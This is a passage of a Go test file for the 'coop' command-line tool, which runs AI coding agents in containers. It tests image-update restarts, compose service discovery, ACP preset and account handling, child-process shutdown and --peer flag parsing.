	})

	t.Run("partial removal reports progress", func(t *testing.T) {
		rt, _ := boxesShim{boxes: sessionsInTwoProjects, rmFails: "harbor-editor"}.build(t)
		a := &app{rt: rt, rtSet: true}
		supervised, _, recycleErr := a.recycleBoxes("", replaced)
		if recycleErr == nil || !strings.Contains(recycleErr.Error(), "1 removed before failure") ||
			!strings.Contains(recycleErr.Error(), "container remove broke") {
			t.Fatalf("partial removal error = %v, want count and runtime diagnostic", recycleErr)
		}
		if supervised != 0 {
			t.Fatalf("partial removal reported %d restarted sessions; a failed removal counts none", supervised)
		}
	})

	// Building again would find the image current and restart nothing, so the advice after a
	// failed restart must be the step that does move a session: reconnecting it.
	t.Run("failure points at a reconnect", func(t *testing.T) {
		rt, _ := boxesShim{boxes: sessionsInTwoProjects, queryFails: true}.build(t)
		a := &app{rt: rt, rtSet: true}
		var code int
		out := captureTerminal(t, func() {
			code, _ = a.reportRecycle("", "Box image built", []box.ImageChange{{Before: sharedBaseBefore, After: sharedBaseAfter}})
		})
		if code != 1 || !strings.Contains(out, "reconnect your editor to use the new image") || strings.Contains(out, "coop build again") {
			t.Fatalf("restart failure = %d:\n%s", code, out)
		}
	})
}

func TestUpdateRestartsOnlySessionsOnTheReplacedImage(t *testing.T) {
	t.Setenv("XDG_STATE_HOME", t.TempDir())
	rt, trace := boxesShim{before: sharedBaseBefore, after: sharedBaseAfter, boxes: sessionsInTwoProjects}.build(t)
	cfg := &config.Config{RepoOverride: t.TempDir(), BoxHome: t.TempDir(), BaseImage: "coop-box:5db4c3f8c69555471772326ae9c3e960"}
	cfg.SetEgress("open")
	a := &app{cfg: cfg, rt: rt, rtSet: true}
	var code int
	out := captureTerminal(t, func() { code, _ = a.cmdUpdate([]string{"--box-only"}) })
	if code != 0 || !strings.Contains(out, "2 supervised editor sessions will reconnect") {
		t.Fatalf("update = %d:\n%s", code, out)
	}
	if removed := removedBoxes(t, trace); !slices.Equal(removed, []string{"atlas-editor", "harbor-editor"}) {
		t.Errorf("update removed %q, want only the editor sessions on the replaced base", removed)
	}
}

func TestCmdUpReportsResolvedServiceNames(t *testing.T) {
	for _, tc := range []struct {
		name     string
		services []string
	}{
		{name: "db and keycloak", services: []string{"db", "keycloak"}},
		{name: "different names", services: []string{"api", "worker"}},
	} {
		t.Run(tc.name, func(t *testing.T) {
			repo := t.TempDir()
			if err := os.MkdirAll(filepath.Join(repo, ".agent"), 0o755); err != nil {
				t.Fatal(err)
			}
			var compose strings.Builder
			compose.WriteString("services:\n")
			for _, service := range tc.services {
				compose.WriteString("  " + service + ":\n    image: example/" + service + "\n")
			}
			if err := os.WriteFile(filepath.Join(repo, ".agent", "compose.yml"), []byte(compose.String()), 0o644); err != nil {
				t.Fatal(err)
			}
			a := &app{
				cfg:   &config.Config{RepoOverride: repo},
				rt:    composeUpRuntime(t, tc.services, 0),
				rtSet: true,
			}
			var code int
			var runErr error
			out := captureStderr(t, func() { code, runErr = a.cmdUp(nil) })
			if code != 0 || runErr != nil {
				t.Fatalf("cmdUp = (%d, %v), want success; stderr:\n%s", code, runErr, out)
			}
			want := "✓ Services ready: " + strings.Join(tc.services, ", ")
			if !strings.Contains(out, want) {
				t.Errorf("cmdUp output missing %q:\n%s", want, out)
			}
			if strings.Contains(out, "redis") {
				t.Errorf("cmdUp invented an unconfigured redis service:\n%s", out)
			}
		})
	}
}

func TestCmdUpStopsWhenServiceDiscoveryFails(t *testing.T) {
	repo := t.TempDir()
	if err := os.MkdirAll(filepath.Join(repo, ".agent"), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(repo, ".agent", "compose.yml"),
		[]byte("services:\n  db:\n    image: postgres:18\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	a := &app{
		cfg:   &config.Config{RepoOverride: repo},
		rt:    composeUpRuntime(t, nil, 19),
		rtSet: true,
	}
	var code int
	var runErr error
	out := captureStderr(t, func() { code, runErr = a.cmdUp(nil) })
	if code == 0 || runErr == nil ||
		!strings.Contains(out, "Compose config --services exited with status 19.") ||
		!strings.Contains(out, "then run coop up again.") {
		t.Fatalf("cmdUp discovery failure = (%d, %v), want named failure:\n%s", code, runErr, out)
	}
	if strings.Contains(out, "Services ready") {
		t.Errorf("cmdUp printed success after discovery failed:\n%s", out)
	}
}

// A pipe hands Compose's progress over in whatever pieces it likes, so a line split across writes
// is still one line, a repeat is dropped wherever it lands, and a last line without its newline
// still comes out once the command is done.
func TestDistinctLinesDropsRepeatsAcrossWrites(t *testing.T) {
	var out strings.Builder
	lines := &distinctLines{w: &out}
	for _, chunk := range []string{" Network n Crea", "ting\n Volume v Creating\n Netw", "ork n Creating\n", " Volume v Creating\nexit"} {
		if n, err := lines.Write([]byte(chunk)); n != len(chunk) || err != nil {
			t.Fatalf("Write(%q) = (%d, %v)", chunk, n, err)
		}
	}
	lines.flush()
	if want := " Network n Creating\n Volume v Creating\nexit"; out.String() != want {
		t.Fatalf("passed %q, want %q", out.String(), want)
	}
}

// The inner process reads its target and preset from the environment, which can carry tokens, so a
// refusal names the variable and never its value.
func TestACPInnerRefusalsNeverEchoTheEnvironment(t *testing.T) {
	const secret = "sk-secret-token"
	for name, env := range map[string]map[string]string{
		"COOP_ACP_PRESET": {"COOP_ACP_PRESET": secret, "COOP_ACP_TARGET": "claude"},
		"COOP_ACP_TARGET": {"COOP_ACP_TARGET": "claude:" + secret + ":bad target"},
	} {
		t.Run(name, func(t *testing.T) {
			t.Setenv("COOP_ACP_INNER", "1")
			for key, value := range env {
				t.Setenv(key, value)
			}
			cfg := &config.Config{ConfigDir: t.TempDir(), RepoOverride: t.TempDir(), HomeInBox: "/home/node", BoxHome: t.TempDir(), BaseImage: "test-base", ImageOverride: "test-image", Homes: true, Egress: "none"}
			a := &app{cfg: cfg, rt: recordingRuntime(t, filepath.Join(t.TempDir(), "runtime-args")), rtSet: true}
			code, err := a.cmdACP(nil)
			if code != 2 || err == nil || !strings.Contains(err.Error(), name) || strings.Contains(err.Error(), secret) {
				t.Errorf("cmdACP = (%d, %v), want exit 2 naming %s without its value", code, err, name)
			}
		})
	}
}

func TestACPInnerEmptyPresetSelectionClearsPositionalPreset(t *testing.T) {
	t.Setenv("COOP_ACP_INNER", "1")
	t.Setenv("COOP_ACP_PRESET", "")
	t.Setenv("COOP_ACP_TARGET", "claude")

	configDir := t.TempDir()
	cfg := &config.Config{
		ConfigDir: configDir, RepoOverride: t.TempDir(), HomeInBox: "/home/node", BoxHome: t.TempDir(),
		BaseImage: "test-base", ImageOverride: "test-image", Homes: true, Egress: "none",
	}
	signInCred(t, cfg, "antigravity", "default")
	recorder := filepath.Join(t.TempDir(), "runtime-args")
	a := &app{cfg: cfg, rt: recordingRuntime(t, recorder), rtSet: true}
	code, err := a.cmdACP([]string{"missing-positional-preset", "--peer", "antigravity"})
	if err != nil || code != 0 {
		t.Fatalf("inner ACP clear = (%d, %v), want success without loading the positional preset", code, err)
	}
	if a.preset != nil {
		t.Errorf("empty COOP_ACP_PRESET must clear positional preset, retained %+v", a.preset)
	}
}

func TestACPInnerSelectedPresetAndTargetReplaceLaunchState(t *testing.T) {
	t.Setenv("COOP_ACP_INNER", "1")
	t.Setenv("COOP_ACP_PRESET", "selected")
	t.Setenv("COOP_ACP_TARGET", "codex:acp-selected/high")

	repo := t.TempDir()
	presetDir := filepath.Join(repo, ".agent", "presets", "selected")
	if err := os.MkdirAll(presetDir, 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(presetDir, "preset.yaml"), []byte(`lead:
  agent: [claude:stale-first/high, codex:acp-selected/high]
roles:
  critic:
    mode: consult
    agent: antigravity:role-selected
`), 0o600); err != nil {
		t.Fatal(err)
	}
	cfg := &config.Config{
		ConfigDir: t.TempDir(), RepoOverride: repo, HomeInBox: "/home/node", BoxHome: t.TempDir(),
		BaseImage: "test-base", ImageOverride: "test-image", Homes: true, Egress: "none",
	}
	for _, provider := range []string{"antigravity", "claude", "codex"} {
		signInCred(t, cfg, provider, "default")
	}
	recorder := filepath.Join(t.TempDir(), "runtime-args")
	a := &app{cfg: cfg, rt: recordingRuntime(t, recorder), rtSet: true}
	code, err := a.cmdACP([]string{"missing-positional-preset"})
	if err != nil || code != 0 {
		t.Fatalf("inner ACP selected migration = (%d, %v), want success", code, err)
	}
	if a.preset == nil || a.preset.Name != "selected" {
		t.Fatalf("inner ACP loaded preset = %#v, want selected", a.preset)
	}
	if model, effort := cfg.ModelFor("codex"), cfg.EffortFor("codex"); model != "acp-selected" || effort != "high" {
		t.Fatalf("inner ACP effective target = codex:%s/%s, want codex:acp-selected/high", model, effort)
	}
	args, err := os.ReadFile(recorder)
	if err != nil {
		t.Fatal(err)
	}
	for _, want := range []string{"codex-acp", "COOP_CONSULT_CRITIC_TARGETS=antigravity:role-selected", ":/usr/local/bin/coop-consult:ro"} {
		if !strings.Contains(string(args), want) {
			t.Errorf("inner ACP selected assembly missing %q:\n%s", want, args)
		}
	}
	if strings.Contains(string(args), "stale-first") {
		t.Errorf("inner ACP assembly retained the old launch rung:\n%s", args)
	}
}

// A preset's later rung runs as itself: the first rung's model, effort and +fast do not fill the
// slots the rung leaves empty, so a plain claude rung after claude:first-model/high+fast runs at
// the provider's defaults and normal speed.
func TestACPInnerPresetRungDoesNotInheritTheFirstRung(t *testing.T) {
	t.Setenv("COOP_ACP_INNER", "1")
	t.Setenv("COOP_ACP_PRESET", "ladder")
	t.Setenv("COOP_ACP_TARGET", "claude")
	t.Setenv("COOP_CLAUDE_MODEL", "")

	repo := t.TempDir()
	presetDir := filepath.Join(repo, ".agent", "presets", "ladder")
	if err := os.MkdirAll(presetDir, 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(presetDir, "preset.yaml"), []byte("lead:\n  agent: [claude:first-model/high+fast, claude]\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	cfg := &config.Config{
		ConfigDir: t.TempDir(), RepoOverride: repo, HomeInBox: "/home/node", BoxHome: t.TempDir(),
		BaseImage: "test-base", ImageOverride: "test-image", Homes: true, Egress: "none",
	}
	signInCred(t, cfg, "claude", "default")
	recorder := filepath.Join(t.TempDir(), "runtime-args")
	a := &app{cfg: cfg, rt: recordingRuntime(t, recorder), rtSet: true}
	if code, err := a.cmdACP(nil); err != nil || code != 0 {
		t.Fatalf("inner ACP on the plain rung = (%d, %v), want success", code, err)
	}
	if model, effort, fast := cfg.ModelFor("claude"), cfg.EffortFor("claude"), cfg.FastFor("claude"); model != "" || effort != "" || fast {
		t.Errorf("the plain rung runs model %q, effort %q, fast %v; want the defaults at normal speed", model, effort, fast)
	}
	args, err := os.ReadFile(recorder)
	if err != nil {
		t.Fatal(err)
	}
	if strings.Contains(string(args), "first-model") {
		t.Errorf("the plain rung's box carries the first rung's model:\n%s", args)
	}
}

func TestACPPlainInnerTargetDoesNotLoadPreset(t *testing.T) {
	t.Setenv("COOP_ACP_INNER", "1")
	t.Setenv("COOP_ACP_TARGET", "claude")

	configDir := t.TempDir()
	cfg := &config.Config{
		ConfigDir: configDir, RepoOverride: t.TempDir(), HomeInBox: "/home/node", BoxHome: t.TempDir(),
		BaseImage: "test-base", ImageOverride: "test-image", Homes: true, Egress: "none",
	}
	recorder := filepath.Join(t.TempDir(), "runtime-args")
	a := &app{cfg: cfg, rt: recordingRuntime(t, recorder), rtSet: true}
	code, err := a.cmdACP([]string{"claude"})
	if err != nil || code != 0 {
		t.Fatalf("plain inner ACP target = (%d, %v), want an ordinary run", code, err)
	}
	args, err := os.ReadFile(recorder)
	if err != nil {
		t.Fatal(err)
	}
	shared, err := box.NativeHomePath(cfg, "claude", cfg.ActiveProfile("claude"), cfg.RepoOverride, true)
	if err != nil {
		t.Fatal(err)
	}
	mounts := string(args)
	if !strings.Contains(mounts, "source="+shared+"/projects,target=/home/node/.claude/projects") ||
		!strings.Contains(mounts, "source="+shared+"/file-history,target=/home/node/.claude/file-history") ||
		!strings.Contains(mounts, "coop-settings-claude-draft-") ||
		strings.Contains(mounts, "source="+shared+",target=/home/node/.claude") || strings.Contains(mounts, "acp-sessions") {
		t.Fatalf("plain inner ACP needs private settings and repository-local conversations:\n%s", args)
	}
}

func TestACPPresetSupervisorDoesNotPinSkippedFirstAccount(t *testing.T) {
	repo := t.TempDir()
	presetDir := filepath.Join(repo, ".agent", "presets", "rotate")
	if err := os.MkdirAll(presetDir, 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(presetDir, "preset.yaml"), []byte(`lead:
  agent: [claude@ghost, codex@work]
roles:
  critic:
    mode: consult
    agent: claude
`), 0o644); err != nil {
		t.Fatal(err)
	}
	cfg := openNetwork(&config.Config{ConfigDir: t.TempDir(), RepoOverride: repo})
	signInCred(t, cfg, "claude", "default")
	signInCred(t, cfg, "codex", "work")

	approveTestProjectAccounts(t, cfg, repo)
	called := false
	a := &app{cfg: cfg, acpSupervise: func(_ []string, ctrl *acpctl.Control) (int, error) {
		called = true
		target, presetName, ok := ctrl.SpawnTarget()
		if !ok || presetName != "rotate" || target.String() != "codex@work" {
			t.Errorf("supervisor target = (%s, %q, %v), want codex@work + rotate", target.String(), presetName, ok)
		}
		return 0, nil
	}}
	code, err := a.cmdACP([]string{"rotate"})
	if err != nil || code != 0 || !called {
		t.Fatalf("ACP preset skipped-first launch = (%d, %v, supervise=%v), want success", code, err, called)
	}
	if got := cfg.ActiveProfile("claude"); got != "default" {
		t.Fatalf("outer ACP pinned skipped claude@ghost, active profile = %q", got)
	}
}

func TestSpawnBoxExportsEmptyPresetSelection(t *testing.T) {
	recorder := filepath.Join(t.TempDir(), "preset-env")
	shim := filepath.Join(t.TempDir(), "inner")
	script := "#!/bin/sh\nprintf 'set:%s' \"${COOP_ACP_PRESET-UNSET}\" > " + strconv.Quote(recorder) + "\n"
	if err := os.WriteFile(shim, []byte(script), 0o755); err != nil {
		t.Fatal(err)
	}
	cfg := &config.Config{ConfigDir: t.TempDir()}
	ctrl := acpctl.New(cfg, "claude", "", "", t.TempDir(), acpctl.Selection{}, nil, nil, acpHost())
	a := &app{cfg: cfg}
	child, err := a.spawnBox(context.Background(), shim, nil, "test-supervisor", ctrl,
		agents.Target{Provider: "claude"}, "", true, io.Discard)
	if err != nil {
		t.Fatal(err)
	}
	defer child.Stop()
	// Wait for the CONTENT, not the file: the shim's redirection creates the file before printf
	// writes it, and a loaded host widens that window.
	var recorded []byte
	wait.For(t, "the inner process recording COOP_ACP_PRESET", func() bool {
		data, err := os.ReadFile(recorder)
		recorded = data
		return err == nil && len(data) > 0
	})
	if string(recorded) != "set:" {
		t.Fatalf("COOP_ACP_PRESET handoff = %q, want present-but-empty", recorded)
	}
}

// A filtered ACP child tears its own gateway down when its run is cancelled, so it is asked with SIGTERM
// and waited for; one that ignores the request, and a child with nothing of its own to tear down, is
// killed.
func TestStopACPChildLetsAFilteredChildTearDownFirst(t *testing.T) {
	start := func(t *testing.T, script string) (int, chan struct{}) {
		t.Helper()
		cmd := exec.Command("sh", "-c", script)
		cmd.SysProcAttr = &syscall.SysProcAttr{Setpgid: true}
		if err := cmd.Start(); err != nil {
			t.Fatal(err)
		}
		exited := make(chan struct{})
		go func() { _ = cmd.Wait(); close(exited) }()
		return cmd.Process.Pid, exited
	}
	marker := filepath.Join(t.TempDir(), "tore-down")
	ready := filepath.Join(t.TempDir(), "ready")
	awaitReady := func(t *testing.T) {
		t.Helper()
		wait.For(t, "the child installing its handler", func() bool { _, err := os.Stat(ready); return err == nil })
		_ = os.Remove(ready)
	}

	pid, exited := start(t, "trap 'echo done > "+marker+"; exit 0' TERM; : > "+ready+"; while :; do sleep 0.05; done")
	awaitReady(t)
	began := time.Now()
	stopACPChild(pid, 10*time.Second)
	<-exited
	if _, err := os.Stat(marker); err != nil || time.Since(began) > 5*time.Second {
		t.Fatalf("the child was not let to tear down on SIGTERM (marker: %v, took %s)", err, time.Since(began))
	}

	pid, exited = start(t, "trap '' TERM; : > "+ready+"; while :; do sleep 0.05; done")
	awaitReady(t)
	began = time.Now()
	stopACPChild(pid, 300*time.Millisecond)
	select {
	case <-exited:
	case <-time.After(wait.Deadline):
		t.Fatal("a child that ignored SIGTERM was never killed")
	}
	if time.Since(began) < 300*time.Millisecond {
		t.Fatal("a child that ignored SIGTERM was killed before its grace ran out")
	}

	_ = os.Remove(marker)
	pid, exited = start(t, "trap 'echo done > "+marker+"; exit 0' TERM; : > "+ready+"; while :; do sleep 0.05; done")
	awaitReady(t)
	stopACPChild(pid, 0)
	<-exited
	if _, err := os.Stat(marker); err == nil {
		t.Fatal("a child with nothing to tear down got SIGTERM instead of being killed")
	}
}

// Stopping the editor cancels the warm fills still in flight: a fill that has not launched its box
// launches nothing, so the pool's reap does not wait for a box no switch will use.
func TestSpawnBoxLaunchesNothingForACancelledFill(t *testing.T) {
	launched := filepath.Join(t.TempDir(), "launched")
	shim := filepath.Join(t.TempDir(), "inner")
	if err := os.WriteFile(shim, []byte("#!/bin/sh\n: > "+strconv.Quote(launched)+"\n"), 0o755); err != nil {
		t.Fatal(err)
	}
	cfg := &config.Config{ConfigDir: t.TempDir()}
	ctrl := acpctl.New(cfg, "codex", "", "", t.TempDir(), acpctl.Selection{}, nil, nil, acpHost())
	a := &app{cfg: cfg}
	cancelled, cancel := context.WithCancel(context.Background())
	cancel()
	child, err := a.spawnBox(cancelled, shim, nil, "warm-supervisor", ctrl, agents.Target{Provider: "codex", Accounts: []string{"default"}}, "", true, io.Discard, forkspace.ExecutionRoleWarm)
	if child != nil {
		child.Stop()
	}
	if err == nil {
		t.Fatal("a cancelled warm fill spawned a box")
	}
	if _, statErr := os.Stat(launched); statErr == nil {
		t.Fatal("a cancelled warm fill launched its inner process")
	}
}

// A warm box never waits out a rate limit: the pool's spawn would sleep until the reset, and closing
// the editor waits for every spawn the pool has in flight. It is refused at once instead, and the pool
// leaves that provider's slot empty; an active spawn still waits, as before.
func TestSpawnBoxRefusesAWarmBoxOnACoolingAccount(t *testing.T) {
	shim := filepath.Join(t.TempDir(), "inner")
	if err := os.WriteFile(shim, []byte("#!/bin/sh\nexit 0\n"), 0o755); err != nil {
		t.Fatal(err)
	}
	cfg := &config.Config{ConfigDir: t.TempDir()}
	ctrl := acpctl.New(cfg, "codex", "", "", t.TempDir(), acpctl.Selection{}, nil, nil, acpHost())
	snapshot := ctrl.Snapshot()
	snapshot.Limited = map[string]time.Time{"codex@default": time.Now().Add(time.Hour)}
	ctrl.Restore(snapshot)
	if !ctrl.Cooling("codex", "default") || ctrl.Cooling("codex", "work") {
		t.Fatal("Cooling does not report the account waiting out its limit")
	}
	a := &app{cfg: cfg}
	target := agents.Target{Provider: "codex", Accounts: []string{"default"}}
	done := make(chan error, 1)
	go func() {
		child, err := a.spawnBox(context.Background(), shim, nil, "warm-supervisor", ctrl, target, "", true, io.Discard, forkspace.ExecutionRoleWarm)
		if child != nil {
			child.Stop()
		}
		done <- err
	}()
	select {
	case err := <-done:
		if err == nil || !strings.Contains(err.Error(), "waiting out a rate limit") {
			t.Fatalf("a warm spawn on a cooling account = %v, want it refused", err)
		}
	case <-time.After(wait.Deadline):
		t.Fatal("a warm spawn is sleeping until the account's reset")
	}
}

func TestSpawnBoxKeepsNativeAuthInOpenACPAndRefusesItInFilteredACP(t *testing.T) {
	shim := filepath.Join(t.TempDir(), "inner")
	if err := os.WriteFile(shim, []byte("#!/bin/sh\nexit 0\n"), 0o755); err != nil {
		t.Fatal(err)
	}
	for _, tc := range []struct {
		name     string
		provider string
		prepare  func(*testing.T, *config.Config)
	}{
		{name: "Antigravity Google sign-in", provider: "antigravity", prepare: func(t *testing.T, cfg *config.Config) {
			signInCred(t, cfg, "antigravity", "default")
		}},
		{name: "Grok API key", provider: "grok", prepare: func(t *testing.T, cfg *config.Config) {
			if err := os.WriteFile(cfg.EnvFile(), []byte("XAI_API_KEY=host-key\n"), 0o600); err != nil {
				t.Fatal(err)
			}
		}},
	} {
		t.Run(tc.name, func(t *testing.T) {
			cfg := &config.Config{ConfigDir: t.TempDir()}
			tc.prepare(t, cfg)
			target := agents.Target{Provider: tc.provider, Accounts: []string{"default"}}
			ctrl := acpctl.New(cfg, tc.provider, "", "", t.TempDir(), acpctl.Selection{Account: "default"}, nil, nil, acpHost())
			a := &app{cfg: cfg}
			child, err := a.spawnBox(context.Background(), shim, nil, "open-supervisor", ctrl, target, "", true, io.Discard)
			if err != nil {
				t.Fatalf("open ACP rejected native auth: %v", err)
			}
			child.Stop()

			a.acpCapture = &box.CapturedEgress{}
			if child, err := a.spawnBox(context.Background(), shim, nil, "filtered-supervisor", ctrl, target, "", true, io.Discard); err == nil {
				child.Stop()
				t.Fatal("filtered ACP accepted an unqualified native authentication family")
			}
		})
	}
}

func TestFilteredACPAccountBindingsPinTheSupervisorsProfiles(t *testing.T) {
	cfg := &config.Config{ConfigDir: t.TempDir()}
	cfg.SetActiveProfile("antigravity", "new-default")
	bindings, err := applyACPAccountBindings(cfg, `{"codex":{"account":"work","default":"default"},"antigravity":{"account":"portable","default":"default"}}`)
	if err != nil {
		t.Fatal(err)
	}
	if got := cfg.ActiveProfile("codex"); got != "work" {
		t.Fatalf("Codex binding = %q, want work", got)
	}
	if got := cfg.ActiveProfile("antigravity"); got != "portable" {
		t.Fatalf("Antigravity binding followed changed default: %q", got)
	}
	for _, raw := range []string{"", `{}`, `{"antigravity":{}}`, `{"unknown":{"account":"default","default":"default"}}`} {
		if _, err := applyACPAccountBindings(cfg, raw); err == nil {
			t.Fatalf("malformed account binding %q was accepted", raw)
		}
	}
	p := &preset.Preset{LeadTargets: []agents.Target{{Provider: "codex"}}, Roles: []preset.Role{{
		Name: "critic", Mode: preset.ModeConsult, Targets: []agents.Target{{Provider: "antigravity"}},
	}}}
	if err := validateACPAccountBindings(cfg, box.RunSpec{Agent: "codex", Homes: true, Preset: p}, bindings); err != nil {
		t.Fatal(err)
	}
	p.Roles = append(p.Roles, preset.Role{Name: "new", Mode: preset.ModeConsult, Targets: []agents.Target{{Provider: "grok"}}})
	if err := validateACPAccountBindings(cfg, box.RunSpec{Agent: "codex", Homes: true, Preset: p}, bindings); err == nil {
		t.Fatal("a role added after supervisor validation had no exact account binding")
	}
}

// TestFilteredACPChildKeepsTheAdmittedDefaultWhenTheDefaultChanges: marking another default while a
// session runs (a hold, or a move to another account) must not refuse the next child, and the child
// must not reinterpret provider-wide env authority under the new default.
func TestFilteredACPChildKeepsTheAdmittedDefaultWhenTheDefaultChanges(t *testing.T) {
	dir := t.TempDir()
	supervisor := &config.Config{ConfigDir: dir, RepoOverride: t.TempDir()}
	signInCred(t, supervisor, "claude", "default")
	signInCred(t, supervisor, "claude", "personal")
	a := &app{cfg: supervisor}
	hold := agents.Target{Provider: "claude", Accounts: []string{"default"}}
	move := agents.Target{Provider: "claude", Accounts: []string{"personal"}}

	// Another terminal runs `coop credentials claude personal default`; the child loads it from disk.
	other := &config.Config{ConfigDir: dir}
	if err := other.SetDefaultProfile("claude", "personal"); err != nil {
		t.Fatal(err)
	}
	for name, lead := range map[string]agents.Target{"hold": hold, "move": move} {
		_, bindings, err := a.acpFilteredSpawnScope(lead, "")
		if err != nil {
			t.Fatal(name, err)
		}
		raw, err := json.Marshal(bindings)
		if err != nil {
			t.Fatal(err)
		}
		child := other.Clone()
		got, err := applyACPAccountBindings(child, string(raw))
		if err != nil {
			t.Fatalf("%s: child refused after the default changed: %v", name, err)
		}
		if child.ActiveProfile("claude") != lead.Account() || child.DefaultProfileOf("claude") != "default" {
			t.Fatalf("%s: child account %q, default %q", name, child.ActiveProfile("claude"), child.DefaultProfileOf("claude"))
		}
		if err := validateACPAccountBindings(child, box.RunSpec{Agent: "claude", Homes: true}, got); err != nil {
			t.Fatalf("%s: %v", name, err)
		}
	}
	if other.DefaultProfileOf("claude") != "personal" {
		t.Fatal("the child's pin leaked into the person's default")
	}
}

// A session-service child reads defaults from the account authority, not its private config.
func TestSessionServiceACPChildKeepsTheAdmittedDefaultWhenTheDefaultChanges(t *testing.T) {
	authority := t.TempDir()
	if err := (&config.Config{ConfigDir: authority}).SetDefaultProfile("claude", "personal"); err != nil {
		t.Fatal(err)
	}
	child, err := (&config.Config{ConfigDir: t.TempDir()}).WithNativeAuthorityRoot(authority)
	if err != nil {
		t.Fatal(err)
	}
	if _, err := applyACPAccountBindings(child, `{"claude":{"account":"default","default":"default"}}`); err != nil {
		t.Fatal(err)
	}
	if got := child.NativeAuthorityConfig().DefaultProfileOf("claude"); got != "default" {
		t.Fatalf("the child's authority treats %q as the default, want the admitted default", got)
	}
}

// TestExtractPeer: --peer is REPEATABLE, one peer target per flag. A valueless occurrence errors
// (points at the repeatable form); each value is collected in order; after `--` an agent's own
// --peer passes through verbatim.
func TestExtractPeer(t *testing.T) {
	cases := []struct {
		args     []string
		want     []string
		wantRest []string
		wantErr  bool
	}{
		{nil, nil, nil, false},
		{[]string{"-p", "hi"}, nil, []string{"-p", "hi"}, false},
		{[]string{"--peer", "codex"}, []string{"codex"}, nil, false},
		{[]string{"--peer", "codex:gpt-5.5", "--peer", "antigravity"}, []string{"codex:gpt-5.5", "antigravity"}, nil, false},
		{[]string{"--peer=codex", "-p", "hi"}, []string{"codex"}, []string{"-p", "hi"}, false},
		{[]string{"-p", "hi", "--peer", "antigravity"}, []string{"antigravity"}, []string{"-p", "hi"}, false},
		// A valueless --peer errors (points at the repeatable form).
		{[]string{"--peer"}, nil, nil, true},
		{[]string{"--peer", "--other"}, nil, nil, true},
		// After --, a --peer is the agent's own arg, not coop's — passed through verbatim.
		{[]string{"--", "--peer", "x"}, nil, []string{"--", "--peer", "x"}, false},
	}
	for _, c := range cases {
		got, rest, err := extractPeer("coop run", c.args)
		if (err != nil) != c.wantErr {
			t.Errorf("extractPeer(%v) err=%v, wantErr=%v", c.args, err, c.wantErr)
			continue
		}
		if c.wantErr {
			continue
		}
		if !slices.Equal(got, c.want) || !slices.Equal(rest, c.wantRest) {
			t.Errorf("extractPeer(%v) = (%v, %v), want (%v, %v)", c.args, got, rest, c.want, c.wantRest)
		}
	}
}

// TestResolvePeers: a --peer value is one peer target — a known, authed provider with an optional
// :model and NO account. An @account, an unauthed provider, and an unknown provider each error
// (naming the peer); an empty list is no peers, no error.
func TestResolvePeers(t *testing.T) {
	dir := t.TempDir()
	// claude authed (a credential file); antigravity/codex not signed in.
	cfg := &config.Config{ConfigDir: dir}
	seedNativeFixture(t, cfg, "claude", "default")
	a := &app{cfg: cfg}

	peers, err := a.resolvePeers("coop claude", []string{"claude:opus-4.8"})
	if err != nil || len(peers) != 1 || peers[0].Provider != "claude" || peers[0].Model != "opus-4.8" {
		t.Fatalf("resolvePeers(claude:opus-4.8) = (%+v, %v)", peers, err)
	}
	if _, err := a.resolvePeers("coop claude", []string{"claude@work"}); err == nil {
		t.Error("a peer with an @account must be rejected (one account per provider in a run)")
	}
	if _, err := a.resolvePeers("coop claude", []string{"codex"}); err == nil {
		t.Error("an unauthed peer must be rejected")
	}
	if _, err := a.resolvePeers("coop claude", []string{"borg"}); err == nil {
		t.Error("an unknown provider must be rejected")
	}
	// Every peer's form comes before any sign-in: one typed wrong is refused as such even after a
	// peer that is not signed in.
	if _, err := a.resolvePeers("coop claude", []string{"codex", "claude@work"}); err == nil ||
		!strings.HasPrefix(err.Error(), "Peers share this run's selected accounts") {
		t.Errorf("an unauthed peer, then one with an @account = %v, want the @account refusal", err)
	}
	if peers, err := a.resolvePeers("coop claude", nil); err != nil || peers != nil {
		t.Errorf("resolvePeers(nil) = (%v, %v), want (nil, nil)", peers, err)
	}
}

// A refusal must name the peer the user actually typed. Reporting only the provider ("codex") for
// a `--peer codex:gpt-5.6-sol` sends them hunting for a peer they never named. And the signed-in
// set is taken ONCE for the whole slice: resolvePeerTargets receives it, so nothing in the loop can
// re-scan the credential store per peer.
func TestResolvePeersNamesTheFullPeerAndScansOnce(t *testing.T) {
	dir := t.TempDir()
	cfg := &config.Config{ConfigDir: dir}
	seedNativeFixture(t, cfg, "claude", "default")
	a := &app{cfg: cfg}

	_, err := a.resolvePeers("coop claude", []string{"codex:gpt-5.6-sol"})
	if err == nil || !strings.Contains(err.Error(), "Codex needs a usable account") {
		t.Fatalf("unauthed peer error = %v, want the shared account refusal", err)
	}
	if !strings.Contains(err.Error(), "coop login codex") {
		t.Errorf("the remedy must still name the provider to log into, got %v", err)
	}
	// The list handed in is the only authority: claude IS signed in on disk, so a refusal here can
	// only come from the passed slice — the scan is an input, never re-derived inside the loop.
	if _, err := resolvePeerTargets("coop claude", []string{"claude:opus-4.8"}, nil); err == nil ||
		!strings.Contains(err.Error(), "Claude needs a usable account") {
		t.Errorf("resolvePeerTargets ignored the signed-in list it was given: %v", err)
	}
	peers, err := resolvePeerTargets("coop claude", []string{"claude:opus-4.8", "codex"}, []string{"claude", "codex"})
	if err != nil || len(peers) != 2 {
		t.Fatalf("every peer in the given list = (%+v, %v), want both accepted", peers, err)
	}
}

// An unknown peer agent is named as the --peer value, and its correction keeps --peer: "for coop
// claude" with "coop claude claude" reads as a refusal of the lead agent the command names.
func TestUnknownPeerAgentNamesThePeerOption(t *testing.T) {
	for _, tc := range []struct{ peer, want string }{
		{"nope", "Choose antigravity, claude, codex, or grok."},
		{"clade:opus", "coop claude --peer claude:opus"},
	} {
		_, err := resolvePeerTargets("coop claude", []string{tc.peer}, agents.Names())
		got := usageBlock(t, err)
		head := `Unknown agent "` + tc.peer + `" for "--peer" in "coop claude"`
		if !strings.Contains(got, head) || !strings.Contains(got, tc.want) {
			t.Errorf("--peer %s refusal should say %q and %q:\n%s", tc.peer, head, tc.want, got)
		}
	}
}

// TestCmdLoginTarget: the account rides the target (coop login claude@work); a stray --credential
